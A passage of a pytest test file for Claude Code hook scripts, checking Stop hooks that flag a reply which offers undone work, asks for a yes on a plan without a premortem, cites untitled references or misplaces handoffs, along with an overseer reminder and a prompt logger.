    voice = _footer(
        WRITING_HOOKS / "lib" / "voice-common.sh", "VOICE_END_REPORT_FOOTER"
    )
    assert voice == _canon_footer()
    mod = re.search(
        r"export const END_REPORT_FOOTER =\s*'(.+?)'$",
        (DEV_HOOKS / "hooks" / "register.tsx").read_text(),
        re.MULTILINE,
    ).group(1)
    assert mod == _canon_footer()


# ── closing-offer-reminder.sh (Stop) ─────────────────────────────────────────────────
def _closing_offer(tmp_path, last, *, lines=None, active=False, **env):
    transcript = tmp_path / "t.jsonl"
    lines = _turn(["Read"]) if lines is None else lines
    transcript.write_text("\n".join(json.dumps(x) for x in lines) + "\n")
    payload = {"transcript_path": str(transcript), "session_id": "co"}
    if last is not None:
        payload["last_assistant_message"] = last
    if active:
        payload["stop_hook_active"] = True
    overrides = {"CLAUDE_CODE_ENTRYPOINT": None, "DEV_HOOKS_ORCHESTRATED": None}
    overrides.update(env)
    return run_hook(
        "closing-offer-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(**overrides),
    )


@pytest.mark.parametrize(
    "closing",
    [
        "Want me to add the same check to the other two callers?",
        "Do you want me to write the tests as well?",
        "Should I also update the README?",
        "Shall I refactor the helper while I'm here?",
        "Would you like me to run the full suite?",
        "Let me know if you want the dark-mode variant too.",
        "Let me know if you'd like me to wire it into the CLI.",
        "Next steps could be adding a cache and a retry.",
        "If you'd like, I can also add a dry-run flag.",
        "Happy to add the fixtures if you want.",
        "**Want me to** fix the remaining lint warnings?",
    ],
)
def test_closing_offer_fires_on_an_offer_of_undone_work(tmp_path, closing):
    r = _closing_offer(tmp_path, f"I fixed the parser.\n\n{closing}")
    assert stop_blocked(r), closing
    reason = _reason(r)
    assert reason.startswith("[closing-offer]")
    assert closing in reason
    assert "which rule stops you" in reason


def test_closing_offer_reads_the_your_move_ask_at_the_top(tmp_path):
    last = (
        "**Your move:** Want me to port the other three hooks too?\n"
        "**Changed:** one hook.\n\nDetails (skippable)\n"
        + "\n".join(f"- detail {i}" for i in range(12))
    )
    assert stop_blocked(_closing_offer(tmp_path, last))


def test_closing_offer_falls_back_to_the_transcript(tmp_path):
    lines = _turn(["Edit"]) + [_said("Done.\n\nWant me to add tests?")]
    assert stop_blocked(_closing_offer(tmp_path, None, lines=lines))
    # An earlier turn's offer is not this turn's last message.
    lines += _turn(["Edit"], prompt="yes") + [_said("Added the tests.")]
    assert _closing_offer(tmp_path, None, lines=lines).stdout.strip() == ""


def test_closing_offer_blocks_once_per_natural_stop(tmp_path):
    last = "Fixed.\n\nWant me to also fix the other callers?"
    assert stop_blocked(_closing_offer(tmp_path, last))
    # The reply that block forced is not checked again, so it can't loop.
    assert _closing_offer(tmp_path, last, active=True).stdout.strip() == ""
    assert _closing_offer(tmp_path, last, active=True).stdout.strip() == ""
    # The next natural stop re-arms it.
    assert stop_blocked(_closing_offer(tmp_path, last))


def test_closing_offer_checks_another_hooks_forced_reply_once(tmp_path):
    # Another Stop hook blocked a clean message; the rewritten reply ends on an offer.
    assert _closing_offer(tmp_path, "Fixed the parser.").stdout.strip() == ""
    last = "Reviewed.\n\nWant me to also fix the other callers?"
    assert stop_blocked(_closing_offer(tmp_path, last, active=True))
    assert _closing_offer(tmp_path, last, active=True).stdout.strip() == ""


@pytest.mark.parametrize(
    "last",
    [
        "Should I add tests for this?",
        "I can also add a dry-run flag if you'd like.",
        "Tell me if you'd like the tests added.",
        "Would you prefer I refactor the helper first?",
        "**Next steps:**\n- add a cache",
        # The ask sits above the skippable details, or under a bare label or heading.
        "Fixed.\n\nWant me to add tests?\n\nDetails (skippable)\n"
        + "\n".join(f"- detail {i}" for i in range(8)),
        "## Your move\n\nWant me to add tests?\n\n" + "\n".join("x" * 6),
        "- **Your move:** Want me to add tests?\n\n" + "\n".join("x" * 6),
        # A rule named far above the close is about something else.
        "The old schema change was not reversible, so I rewrote it.\n\n"
        + "\n".join(f"Line {i}." for i in range(6))
        + "\nWant me to add tests?",
    ],
)
def test_closing_offer_fires_on_other_shapes_of_offer(tmp_path, last):
    assert stop_blocked(_closing_offer(tmp_path, last)), last


@pytest.mark.parametrize(
    "last",
    [
        # The session-archive question.
        "**Your move:** Archive this session?\n**Changed:** the hook.",
        # One-way or outward-facing actions are the person's call.
        "**Your move:** Merge the branch into main?\n**Recommend:** Yes.",
        "All green.\n\nWant me to push the branch and open the PR?",
        "**Your move:** Should I also send the summary to Brian?",
        "Want me to deploy it to production?",
        "Shall I delete the old backups?",
        "Want me to message Sam about the schema change?",
        "**Your move:** Should I also email the team?",
        "Want me to run `git push origin main`?",
        "Want me to drop the old table?",
        # The one-way action is named in the ask's options, not on the question line.
        "**Your move:** Want me to go ahead?\n1. Merge now — lands on main\n2. Wait",
        "This cannot be reverted, so: want me to run it?",
        "Want me to run it? It needs your 1Password sign in.",
        # Not an offer.
        "You said you did not want me to touch the fixtures, so I left them.",
        "| Should I also add tests? | yes |",
        # The message already names the rule that stopped it.
        "The backfill writes to production, so I stopped.\n\nWant me to run it?",
        "The migration can't be undone, so I left it.\n\nShould I also run it?",
        "Let me know if you want it applied: that step needs your sign-in.",
        # No offer at all.
        "**Your move:** nothing.\n**Changed:** the parser handles empty input.",
        "Which of the two layouts do you prefer?",
        "Let me know if you hit any problems with it.",
        # An offer the turn only quotes or shows as code.
        'The hook matches "Want me to" in the closing lines.\n\nAll tests pass.',
        "The copy now reads:\n\n```\nWant me to save this?\n```\n\nDone.",
        "> Should I also update the docs?\n\nI did that as well.",
        # Earlier in a long message, not the closing lines.
        "I asked myself: should I also cover MultiEdit? Yes, so I did.\n\n"
        + "\n".join(f"Line {i} of the report." for i in range(8)),
    ],
)
def test_closing_offer_silent_on_a_legitimate_close(tmp_path, last):
    assert _closing_offer(tmp_path, last).stdout.strip() == "", last


def test_closing_offer_blocks_an_undoable_offer_beside_a_one_way_ask(tmp_path):
    last = "Want me to add the tests?\n\n**Your move:** Merge the branch into main?"
    assert stop_blocked(_closing_offer(tmp_path, last))


def test_closing_offer_silent_when_opted_out(tmp_path):
    last = "Fixed.\n\nWant me to also fix the other callers?"
    r = _closing_offer(tmp_path, last, DEV_HOOKS_CLOSING_OFFER="false")
    assert r.stdout.strip() == ""


def test_closing_offer_silent_without_a_message(tmp_path):
    assert _closing_offer(tmp_path, None).stdout.strip() == ""


# ── premortem-reminder.sh (Stop) ─────────────────────────────────────────────────────
def _premortem(tmp_path, last, *, lines=None, active=False, **env):
    transcript = tmp_path / "t.jsonl"
    lines = _turn(["Read"]) if lines is None else lines
    transcript.write_text("\n".join(json.dumps(x) for x in lines) + "\n")
    payload = {"transcript_path": str(transcript), "session_id": "pm"}
    if last is not None:
        payload["last_assistant_message"] = last
    if active:
        payload["stop_hook_active"] = True
    overrides = {"CLAUDE_CODE_ENTRYPOINT": None, "DEV_HOOKS_ORCHESTRATED": None}
    overrides.update(env)
    return run_hook(
        "premortem-reminder.sh", stdin=json.dumps(payload), env=base_env(**overrides)
    )


_PM_BATCH = (
    "**Your move:** Three asks; yes to all clears them.\n"
    "1. Move the nightly sync to Minerva first? I recommend yes: it unblocks the TDB "
    "work and the cron there already runs the same job.\n"
    "2. Drop the Airtable mirror after one week of parallel runs? I recommend yes; the "
    "mirror has drifted twice this month.\n"
    "3. Keep the old webhook live until January? I recommend no, since nothing reads "
    "it and it doubles the load on the intake route.\n"
    "**Changed:** nothing yet; this is the plan."
)
_PM_PLAN = (
    "Here is the migration plan for the intake form. The design keeps the old route "
    "running while the new one fills, so headhunters see no gap.\n\n"
    "1. Add the new table and backfill it from the old one.\n"
    "2. Write to both tables for a week and compare the rows each night.\n"
    "3. Switch reads to the new table behind a flag.\n"
    "4. Remove the old table once a week passes with no diff.\n\n"
    "**Your move:** Go ahead with this plan?\n**Recommend:** Yes. Each step can be "
    "rolled back until step 4."
)
_PM_RAN = {
    "type": "assistant",
    "message": {
        "role": "assistant",
        "content": [
            {
                "type": "tool_use",
                "id": "pm",
                "name": "Skill",
                "input": {"skill": "thinking-tools:premortem"},
            }
        ],
    },
}


_PM_STEPS = "\n".join(
    f"{i}. Step {i}: move the intake rows for org group {i} and compare them nightly."
    for i in range(1, 5)
)


@pytest.mark.parametrize(
    "last",
    [
        _PM_BATCH,
        _PM_PLAN,
        # The plan the person asked for comes after Changed.
        "**Your move:** Approve the migration plan below?\n**Recommend:** Yes.\n"
        + f"**Changed:** drafted the plan.\n\nThe plan:\n{_PM_STEPS}",
        # A plan heading right under the Changed bullets, with no blank line.
        "**Your move:** Approve the design?\n**Recommend:** Yes.\n"
        + "**Changed:**\n- drafted it from the intake notes\nDesign:\n"
        + _PM_STEPS,
        # A routine verb that puts the laid-out plan up for a yes.
        "**Your move:** Ship the rollout plan below? I recommend yes.\n\n"
        "Each org group moves on its own night, so a bad night stops one group.\n"
        + _PM_STEPS,
        # Batch items written as tasks, with no question mark.
        "**Your move:** Three asks; yes to all clears them.\n"
        + "\n".join(f"{i}. Run `sync --org {i}`. Recommend: yes." for i in range(1, 4))
        + "\n**Changed:** nothing yet. "
        + "The sync covers every org group and its rows. " * 6,
        # The yes-shaped word sits on its own Recommend line.
        "**Your move:** Build the rollout as laid out below?\n**Recommend:** Yes.\n\n"
        "Each org group moves on its own night, so a bad night stops one group.\n"
        + _PM_STEPS,
    ],
)
def test_premortem_fires_on_a_plan_or_batch_for_a_yes(tmp_path, last):
    r = _premortem(tmp_path, last)
    assert stop_blocked(r)
    reason = _reason(r)
    assert reason.startswith("[premortem]")
    assert "thinking-tools:premortem" in reason


@pytest.mark.parametrize(
    "last",
    [
        # A status report: no question for the person, a long Changed list.
        "**Your move:** nothing.\n**Changed:** the migration plan landed in three steps:\n"
        + "\n".join(
            f"- step {i}: done and checked against the design doc" for i in range(6)
        )
        + "\n"
        + "All tests pass and the rollout is complete. " * 4,
        # A single routine ask, however long the report around it.
        "**Your move:** Merge the branch into main?\n**Recommend:** Yes. CI passed.\n"
        "**Changed:**\n"
        + "\n".join(f"- fixed bug {i} in the parser" for i in range(6))
        + "\n"
        + "The approach was to reuse the helper. " * 6,
        # A routine merge whose subject is a plan word, beside a findings list.
        "**Your move:** Merge the migration PR?\n**Recommend:** Yes.\n"
        "**Changed:** fixed the review findings.\n\nFindings fixed:\n"
        + "\n".join(f"{i}. finding {i} in the backfill script" for i in range(1, 4))
        + "\n"
        + "The backfill now skips rows it already copied. " * 6,
        # A setup line inside Changed keeps its bullets in the Changed block.
        "**Your move:** Approve the approach? I recommend yes.\n"
        "**Changed:**\nFiles edited:\n- a.py\n- b.py\n- c.py\n"
        + "The parser now reads empty input without raising. "
        * 6,
        # A number phrase in the last lines of a report with no Your move block.
        "The parser now handles empty input and the report reads cleanly. "
        * 6
        + "\n- fixed the parser\n- added tests\n\n"
        "I looked at three questions in the issue tracker.\nAll pass.\nDone.",
        # A routine merge beside an unrelated list that names a plan word.
        "**Your move:** Merge the PR into main? I recommend yes.\n"
        "**Changed:** fixed the parser.\n**Proof:**\n- the design screenshot matches\n"
        "- the unit tests pass\n- the lint is clean\n"
        + "The parser now reads empty input without raising. "
        * 6,
        # Short.
        "Plan: 1. a 2. b 3. c. Go ahead?",
        # A question that isn't a yes on a plan.
        "I read the three options in the design doc and the approach section. " * 6
        + "\n\nWhich of the two layouts do you prefer?",
        # The plan only sits inside a code block.
        "The template now reads:\n\n```\n1. plan\n2. plan\n3. plan\nApprove?\n```\n\n"
        + "Done. " * 80,
    ],
)
def test_premortem_silent_without_a_plan_for_a_yes(tmp_path, last):
    assert _premortem(tmp_path, last).stdout.strip() == "", last


_PM_PLAN_PROSE = _PM_PLAN.split("**Your move:**")[0].strip()


def _brief_turn(tmp_path, waiting):
    brief = tmp_path / "scratchpad" / "brief-pm.md"
    brief.parent.mkdir(exist_ok=True)
    brief.write_text(f"## State now\nPlan drafted.\n## Waiting on Mick\n{waiting}\n")
    return _turn(["Read"]) + [_wrote(str(brief))]


def test_premortem_reads_the_asks_in_the_brief_written_this_turn(tmp_path):
    # The message lays out the plan; the ask for a yes lives in the brief, as the trial wants.
    assert _premortem(tmp_path, _PM_PLAN_PROSE).stdout.strip() == ""
    ask = (
        "1. Go ahead with this plan?\n  - Recommend: Yes. Each step can be rolled back."
    )
    lines = _brief_turn(tmp_path, ask)
    r = _premortem(tmp_path, _PM_PLAN_PROSE, lines=lines)
    assert stop_blocked(r)
    assert "puts a plan with" in _reason(r)


def test_premortem_a_plan_in_the_message_wins_over_the_brief_asks(tmp_path):
    # The message asks for a yes on its plan; the brief holds an unrelated routine ask.
    plan = _PM_PLAN_PROSE + "\n\nShall I go ahead with this migration plan?"
    lines = _brief_turn(tmp_path, "1. Review the PR for the parser fix?")
    r = _premortem(tmp_path, plan, lines=lines)
    assert stop_blocked(r)
    assert "puts a migration with" in _reason(r)


def test_premortem_a_brief_with_nothing_waiting_changes_nothing(tmp_path):
    lines = _brief_turn(tmp_path, "- none")
    assert _premortem(tmp_path, _PM_PLAN_PROSE, lines=lines).stdout.strip() == ""
    assert stop_blocked(_premortem(tmp_path, _PM_PLAN, lines=lines))


def test_premortem_silent_when_premortem_ran_this_turn(tmp_path):
    # Transcript lines without timestamps: the turn is found by its opening prompt.
    lines = _turn(["Read"], prompt="plan it") + [_PM_RAN] + _turn(["Read"])[1:]
    assert _premortem(tmp_path, _PM_PLAN, lines=lines).stdout.strip() == ""


def test_premortem_fires_when_it_ran_only_in_an_earlier_turn(tmp_path):
    lines = _turn(prompt="plan it") + [_PM_RAN] + _turn(prompt="now the next plan")
    assert stop_blocked(_premortem(tmp_path, _PM_BATCH, lines=lines))


def test_premortem_blocks_once_per_natural_stop(tmp_path):
    assert stop_blocked(_premortem(tmp_path, _PM_PLAN))
    # The reply that block forced is not checked again, so it can't loop.
    assert _premortem(tmp_path, _PM_PLAN, active=True).stdout.strip() == ""
    # The next natural stop re-arms it.
    assert stop_blocked(_premortem(tmp_path, _PM_PLAN))


def test_premortem_silent_when_opted_out_or_headless(tmp_path):
    assert (
        _premortem(tmp_path, _PM_PLAN, DEV_HOOKS_PREMORTEM="false").stdout.strip() == ""
    )
    r = _premortem(tmp_path, _PM_PLAN, CLAUDE_CODE_ENTRYPOINT="sdk-cli")
    assert r.stdout.strip() == ""


def _emit_stop(lib, fn, **env):
    overrides = {"CLAUDE_CODE_ENTRYPOINT": None, "DEV_HOOKS_ORCHESTRATED": None}
    overrides.update(env)
    r = subprocess.run(
        ["bash", "-c", f'source "$1"; {fn} "do x"', "_", str(lib)],
        env=base_env(**overrides),
        capture_output=True,
        text=True,
    )
    return json.loads(r.stdout)["reason"]


@pytest.mark.parametrize(
    "lib, fn",
    [
        (HOOKS / "lib" / "reminder-common.sh", "reminder_emit_stop"),
        (WRITING_HOOKS / "lib" / "voice-common.sh", "voice_emit_stop"),
    ],
)
def test_stop_reasons_end_with_the_footer(lib, fn):
    assert _emit_stop(lib, fn) == f"do x\n\n{_canon_footer()}"
    assert _emit_stop(lib, fn, CLAUDE_CODE_ENTRYPOINT="sdk-cli") == "do x"


@pytest.mark.parametrize(
    "lib, fn",
    [
        (HOOKS / "lib" / "reminder-common.sh", "reminder_emit_stop"),
        (WRITING_HOOKS / "lib" / "voice-common.sh", "voice_emit_stop"),
    ],
)
def test_a_nested_run_gets_no_footer(lib, fn, claude_pid):
    # The child inherits the parent's CLAUDE_CODE_ENTRYPOINT (claude-vscode, say), so only the
    # nested marker shows that a program reads its replies.
    env = {"CLAUDE_CODE_ENTRYPOINT": "claude-vscode"}
    assert _emit_stop(lib, fn, CLAUDE_PID=claude_pid(True), **env) == "do x"
    footed = _emit_stop(lib, fn, CLAUDE_PID=claude_pid(False), **env)
    assert footed == f"do x\n\n{_canon_footer()}"


@pytest.mark.parametrize(
    "lib, fn",
    [
        (HOOKS / "lib" / "reminder-common.sh", "reminder_prompt_typed"),
        (WRITING_HOOKS / "lib" / "voice-common.sh", "voice_prompt_typed"),
    ],
)
def test_a_nested_run_typed_nothing(lib, fn, claude_pid):
    def typed(pid):
        r = subprocess.run(
            [
                "bash",
                "-c",
                f'source "$1"; PROMPT="build a dashboard"; {fn}; printf %s "$REPLY"',
                "_",
                str(lib),
            ],
            env=base_env(CLAUDE_PID=pid),
            capture_output=True,
            text=True,
        )
        return r.stdout

    assert typed(claude_pid(True)) == ""
    assert typed(claude_pid(False)) == "build a dashboard"


def test_orchestrated_stop_reasons_leave_the_footer_to_the_mod():
    lib = HOOKS / "lib" / "reminder-common.sh"
    assert _emit_stop(lib, "reminder_emit_stop", DEV_HOOKS_ORCHESTRATED="1") == "do x"


# Stop hooks: same opt-out and once-per-session (transcript sentinel) contracts.
# (script, opt-out env var, sentinel, triggering foo.py content)
STOP_REMINDERS = [
    (
        "debug-leftover-reminder.sh",
        "DEV_HOOKS_DEBUG_LEFTOVER",
        DEBUG_SENTINEL,
        "breakpoint()\n",
    ),
    (
        "missing-test-reminder.sh",
        "DEV_HOOKS_MISSING_TEST",
        MISSING_TEST_SENTINEL,
        "def f():\n    return 1\n",
    ),
]


@pytest.mark.parametrize(
    "script,opt_var,sentinel,trigger",
    STOP_REMINDERS,
    ids=[e[0] for e in STOP_REMINDERS],
)
def test_stop_reminder_silent_when_opted_out(
    tmp_path, script, opt_var, sentinel, trigger
):
    init_git_repo(tmp_path)
    (tmp_path / "foo.py").write_text(trigger)
    r = run_hook(
        script,
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
        env=base_env(**{opt_var: "false"}),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@pytest.mark.parametrize(
    "script,opt_var,sentinel,trigger",
    STOP_REMINDERS,
    ids=[e[0] for e in STOP_REMINDERS],
)
def test_stop_reminder_silent_when_already_prompted(
    tmp_path, script, opt_var, sentinel, trigger
):
    init_git_repo(tmp_path)
    (tmp_path / "foo.py").write_text(trigger)
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=1, extra_lines=[sentinel]
    )
    r = run_hook(
        script,
        cwd=tmp_path,
        stdin=json.dumps({"transcript_path": str(transcript)}),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def _stop_commands():
    config = json.loads((DEV_HOOKS / "hooks" / "hooks.json").read_text())
    return [
        h["command"].split("/hooks/scripts/")[1].split('"')[0]
        for group in config["hooks"]["Stop"]
        for h in group["hooks"]
    ]


@pytest.mark.parametrize("script", _stop_commands())
def test_stop_hook_that_finds_nothing_for_this_session_says_nothing(tmp_path, script):
    # A checkout full of another session's work, a stale multi-session plan, and a session
    # that only answered a question: every Stop hook stays silent, adding no turn and no text.
    init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("x\n")
    subprocess.run(["git", "add", "-A"], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-qm", "seed"], cwd=tmp_path, check=True)
    for i in range(30):
        (tmp_path / f"other_{i}.js").write_text(
            f"// note {i}\nconsole.log('x{i}')\n" + "export const v = 1\n" * 40
        )
    plan = tmp_path / ".claude" / "current_plan.md"
    plan.parent.mkdir()
    plan.write_text("# Plan\n")
    os.utime(plan, (time.time() - 3600, time.time() - 3600))
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=1)
    payload = {
        "transcript_path": str(transcript),
        "session_id": "quiet",
        "cwd": str(tmp_path),
        "last_assistant_message": "The flag defaults to off.",
    }
    r = run_hook(
        script,
        cwd=tmp_path,
        stdin=json.dumps(payload),
        env=base_env(CLAUDE_CODE_ENTRYPOINT=None, DEV_HOOKS_ORCHESTRATED=None),
    )
    assert r.returncode == 0, r.stderr
    assert r.stdout.strip() == "", r.stdout


# ── readability-reminder.sh / handoff-reminder.sh (Stop) ──────────────────────────────
def _last_message_hook(script, tmp_path, last, *, active=False, **env):
    payload = {
        "transcript_path": "",
        "session_id": "lm",
        "last_assistant_message": last,
    }
    if active:
        payload["stop_hook_active"] = True
    overrides = {"CLAUDE_CODE_ENTRYPOINT": None, "DEV_HOOKS_ORCHESTRATED": None}
    overrides.update(env)
    return run_hook(script, stdin=json.dumps(payload), env=base_env(**overrides))


@pytest.mark.parametrize(
    ("last", "named"),
    [
        ("Merged PR 6466 and moved on.", "PR 6466"),
        ("Blocked on #5104 until review.", "#5104"),
        ("Filed CS-4519 for the follow-up.", "CS-4519"),
        ("Ran migration 0042 locally.", "migration 0042"),
        ("See [PR 6466](https://github.com/o/r/pull/6466).", "PR 6466"),
        ("Go with option 2.", '"option 2"'),
        ("As in point 3, the job stays.", '"point 3"'),
    ],
)
def test_readability_fires_on_an_untitled_ref_or_a_bare_pointer(tmp_path, last, named):
    r = _last_message_hook("readability-reminder.sh", tmp_path, last)
    assert stop_blocked(r), last
    reason = _reason(r)
    assert reason.startswith("[readability]")
    assert named in reason


@pytest.mark.parametrize(
    "last",
    [
        "Merged [Fix the login race (#6466)](https://github.com/o/r/pull/6466).",
        'Merged PR 6466 "Fix the login race" this morning.',
        "Merged PR 6466: Fix the login race.",
        "Merged the login race fix (#6466) this morning.",
        "Run `gh pr view 6466` to see it.",
        "```\ngit show #1234\n```\nDone.",
        "See https://github.com/o/r/pull/6466#issuecomment-1 for it.",
        "1. Merge now\n2. Wait for CI\n\nI recommend option 2.",
        "I recommend option 2 (wait for CI).",
        "Merged [PR #6466 Fix the login race](https://github.com/o/r/pull/6466).",
        "[PR #6466](https://github.com/o/r/pull/6466): Fix the login race",
        "| #6466 | Fix the login race |",
        "The header uses #333 on white.",
        "At this point 3 tests fail.",
        "**Option B** — keep the flag.\n\nI pick option B.",
    ],
)
def test_readability_stays_quiet_on_titled_refs_and_named_options(tmp_path, last):
    assert stop_allowed(_last_message_hook("readability-reminder.sh", tmp_path, last))


def test_readability_gives_one_pass_per_message(tmp_path):
    last = "Merged PR 6466."
    assert stop_blocked(_last_message_hook("readability-reminder.sh", tmp_path, last))
    # The reply that block forced is never blocked again, so it can't loop.
    assert stop_allowed(
        _last_message_hook("readability-reminder.sh", tmp_path, last, active=True)
    )
    assert stop_blocked(_last_message_hook("readability-reminder.sh", tmp_path, last))


@pytest.mark.parametrize(
    ("last", "named"),
    [
        (
            "**Your move:** Run the import.\n```bash\ncd /x && ./import\n```\n**Changed:** x",
            "a code block",
        ),
        ("**Your move:** Ask Brian to approve the task.\n**Changed:** x", "Brian"),
        ("**Your move:** nothing; Huw has the doc.\n**Changed:** x", "Huw"),
    ],
)
def test_handoff_fires_on_a_command_or_a_colleague_in_your_move(tmp_path, last, named):
    r = _last_message_hook("handoff-reminder.sh", tmp_path, last)
    assert stop_blocked(r), last
    reason = _reason(r)
    assert reason.startswith("[handoff]") and named in reason
    assert "what only Mick or that person can supply" in reason


@pytest.mark.parametrize(
    "last",
    [
        "**Your move:** nothing.\n**Changed:** Brian's task is closed.\n```\nok\n```",
        "**Your move:** Approve the merge into main?\n**Changed:** the parser.",
        "**Changed:** the parser.\nRun `make test` later.",
        "**Your move:** Sampling looks fine.\n**Changed:** x",
    ],
)
def test_handoff_stays_quiet_outside_your_move_and_on_partial_names(tmp_path, last):
    assert stop_allowed(_last_message_hook("handoff-reminder.sh", tmp_path, last))


def test_handoff_reads_the_asks_in_the_brief_written_this_turn(tmp_path):
    brief = tmp_path / "scratchpad" / "brief-x.md"
    brief.parent.mkdir()
    brief.write_text(
        "## State now\nAsk Huw later.\n## Waiting on Mick\n1. Run this:\n"
        "  ```\n  # a shell comment is no heading\n  ls\n  ```\n2. Ask Brian to approve.\n"
        "## Decisions\n- Luca agreed.\n"
    )
    transcript = tmp_path / "t.jsonl"
    transcript.write_text(
        "\n".join(json.dumps(x) for x in _turn(["Edit"]) + [_wrote(str(brief))]) + "\n"
    )
    payload = {
        "transcript_path": str(transcript),
        "session_id": "hb",
        "last_assistant_message": "The PR is open.",
    }
    env = base_env(CLAUDE_CODE_ENTRYPOINT=None, DEV_HOOKS_ORCHESTRATED=None)
    r = run_hook("handoff-reminder.sh", stdin=json.dumps(payload), env=env)
    assert stop_blocked(r)
    # Only the Waiting on Mick section counts: not State now or Decisions.
    assert "(a code block, Brian)" in _reason(r)


def test_handoff_names_are_configurable_and_it_gives_one_pass(tmp_path):
    last = "**Your move:** Ask Priya to rotate the key.\n**Changed:** x"
    assert stop_allowed(_last_message_hook("handoff-reminder.sh", tmp_path, last))
    r = _last_message_hook(
        "handoff-reminder.sh", tmp_path, last, DEV_HOOKS_HANDOFF_NAMES="Priya,Ola"
    )
    assert stop_blocked(r)
    assert stop_allowed(
        _last_message_hook(
            "handoff-reminder.sh",
            tmp_path,
            last,
            active=True,
            DEV_HOOKS_HANDOFF_NAMES="Priya,Ola",
        )
    )


# ── overseer-reminder.sh (PreToolUse Edit|Write|NotebookEdit) ─────────────────────────
def _delegated(tool):
    """A main-thread assistant message that calls `tool`."""
    block = {"type": "tool_use", "id": f"d-{tool}", "name": tool, "input": {}}
    return {"type": "assistant", "message": {"role": "assistant", "content": [block]}}


def _overseer_edit(
    tmp_path, path, *, calls=("Agent",), prompt="p1", sidechain=False, env=None, **extra
):
    tmp_path.mkdir(parents=True, exist_ok=True)
    transcript = tmp_path / "t.jsonl"
    if not transcript.exists():
        lines = _turn(["Read"])
        for tool in calls:
            line = _delegated(tool)
            if sidechain:
                line["isSidechain"] = True
            lines.append(line)
        transcript.write_text("\n".join(json.dumps(x) for x in lines) + "\n")
    payload = {
        "session_id": "ov",
        "transcript_path": str(transcript),
        "cwd": str(tmp_path),
        "prompt_id": prompt,
        "tool_name": "Edit",
        "tool_input": {"file_path": path, "old_string": "a", "new_string": "b"},
        **extra,
    }
    return run_hook(
        "overseer-reminder.sh", stdin=json.dumps(payload), env=base_env(**(env or {}))
    )


def _reminded(r):
    assert r.returncode == 0, r.stderr
    if not r.stdout.strip():
        return False
    out = json.loads(r.stdout)["hookSpecificOutput"]
    assert out["hookEventName"] == "PreToolUse"
    assert "permissionDecision" not in out  # a reminder, never a block
    return "You are an overseer" in out["additionalContext"]


@pytest.mark.parametrize(
    "call",
    [
        "Agent",
        "Task",
        "Workflow",
        "mcp__ccd_session__start_session",
        "mcp__ccd_session__hand_off_to_session",
    ],
)
def test_overseer_reminder_fires_when_an_overseer_edits_source(tmp_path, call):
    assert _reminded(_overseer_edit(tmp_path, "/repo/src/app.ts", calls=[call]))


def test_overseer_reminder_once_per_user_turn(tmp_path):
    assert _reminded(_overseer_edit(tmp_path, "/repo/src/a.ts"))
    assert not _reminded(_overseer_edit(tmp_path, "/repo/src/b.ts"))
    # The next prompt re-arms it.
    assert _reminded(_overseer_edit(tmp_path, "/repo/src/b.ts", prompt="p2"))


@pytest.mark.parametrize(
    "path",
    [
        "/repo/.claude/briefs/brief-x.md",
        "/repo/.claude/current_plan.md",
        "/Users/m/.claude/projects/-repo/memory/fact.md",
        "/private/tmp/claude-501/s/123/scratchpad/notes.md",
    ],
)
def test_overseer_reminder_skips_exempt_paths(tmp_path, path):
    assert not _reminded(_overseer_edit(tmp_path, path))


def test_overseer_reminder_quiet_for_a_worker_and_a_subagent(tmp_path):
    # A session that started nothing; one whose only delegation is inside a subagent.
    assert not _reminded(_overseer_edit(tmp_path / "w", "/repo/src/a.ts", calls=()))
    assert not _reminded(
        _overseer_edit(tmp_path / "s", "/repo/src/a.ts", sidechain=True)
    )
    # The hook firing inside a subagent, even one that called Agent itself.
    sub = _overseer_edit(
        tmp_path / "a", "/repo/src/a.ts", agent_id="a1", agent_type="x"
    )
    assert not _reminded(sub)
    off = {"DEV_HOOKS_OVERSEER_REMINDER": "false"}
    assert not _reminded(_overseer_edit(tmp_path / "o", "/repo/src/a.ts", env=off))


# ── prompt-log.sh ───────────────────────────────────────────────────────────────────
ISO_8601_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$")


PROMPT_LOG_SESSION = "0d5f1c2e-7a41-4b9e-9c3d-2f6a8b1e4c70"


def _prompt_log_path(home):
    return home / ".claude" / "automation-review" / "prompts.jsonl"


def run_prompt_log(tmp_path, *, prompt=None, payload=None, **env_overrides):
    """Run prompt-log.sh with HOME pointed at tmp_path so the log lands under it."""
    if payload is None:
        payload = {"prompt": prompt, "cwd": "/x/y", "session_id": PROMPT_LOG_SESSION}
    stdin = payload if isinstance(payload, str) else json.dumps(payload)
    return run_hook(
        "prompt-log.sh",
        stdin=stdin,
        env=base_env(HOME=str(tmp_path), **{"DEV_HOOKS_PROBE": None, **env_overrides}),
    )


def test_prompt_log_appends_valid_jsonl(tmp_path):
    r = run_prompt_log(tmp_path, prompt="fix the failing CI on this repo")
    assert r.returncode == 0
    assert r.stdout == ""
    assert r.stderr == ""
    lines = _prompt_log_path(tmp_path).read_text().splitlines()
    assert len(lines) == 1
    entry = json.loads(lines[0])
    assert entry["cwd"] == "/x/y"
    assert entry["session_id"] == PROMPT_LOG_SESSION
    assert entry["prompt"] == "fix the failing CI on this repo"
    assert entry["len"] == len("fix the failing CI on this repo")
    assert ISO_8601_RE.match(entry["ts"])


@pytest.mark.parametrize(
    "session_id, cwd, env",
    [
        ("s1", "/x/y", {}),  # a made-up id from a hand-run smoke test
        (
            PROMPT_LOG_SESSION,
            "/tmp/claude-1000/-home-x/abc/scratchpad/probe",
            {},
        ),  # a claude -p probe
        (
            PROMPT_LOG_SESSION,
            "{home}/.cache/replay/runs/a",
            {},
        ),  # a replay harness's disposable clone
        (
            PROMPT_LOG_SESSION,
            "/x/y",
            {"DEV_HOOKS_PROBE": "1"},
        ),  # a harness that says so
    ],
)
def test_prompt_log_skips_probe_sessions(tmp_path, session_id, cwd, env):
    payload = {
        "prompt": "Reply with the single word OK.",
        "cwd": cwd.format(home=tmp_path),
        "session_id": session_id,
    }
    r = run_prompt_log(tmp_path, payload=payload, **env)
    assert r.returncode == 0
    assert not _prompt_log_path(tmp_path).exists()


def test_prompt_log_skips_a_nested_run(tmp_path, claude_pid):
    r = run_prompt_log(
